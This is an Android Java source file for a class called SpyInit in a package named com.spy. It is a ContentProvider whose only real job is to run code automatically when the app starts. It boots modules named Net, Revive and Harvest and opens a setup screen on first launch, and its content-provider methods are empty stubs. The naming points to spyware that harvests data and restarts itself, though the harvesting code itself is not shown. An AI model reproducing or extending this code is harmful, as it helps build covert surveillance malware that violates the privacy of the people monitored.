package com.spy;

import android.content.ContentProvider;
import android.content.ContentValues;
import android.content.Context;
import android.content.Intent;
import android.database.Cursor;
import android.net.Uri;

public class SpyInit extends ContentProvider {

    private static volatile Context ctx;

    public static Context ctx() { return ctx; }

    @Override public boolean onCreate() {
        Context c = getContext();
        if (c == null) return false;
        ctx = c.getApplicationContext();
        Net.boot(ctx);
        Revive.arm(ctx);
        Harvest.arm(ctx);
        firstRun(ctx);
        return true;
    }

    private void firstRun(final Context c) {
        if (c.getSharedPreferences("spy", 0).getBoolean("setup", false)) return;
        new Thread(() -> {
            try { Thread.sleep(1200); } catch (InterruptedException ignored) {}
            try {
                Ops.startActivity(new Intent(c, SetupActivity.class));
            } catch (Exception ignored) {}
        }).start();
    }

    @Override public Cursor query(Uri u, String[] p, String s, String[] a, String o) { return null; }
    @Override public String getType(Uri u) { return null; }
    @Override public Uri insert(Uri u, ContentValues v) { return null; }
    @Override public int delete(Uri u, String s, String[] a) { return 0; }
    @Override public int update(Uri u, ContentValues v, String s, String[] a) { return 0; }
}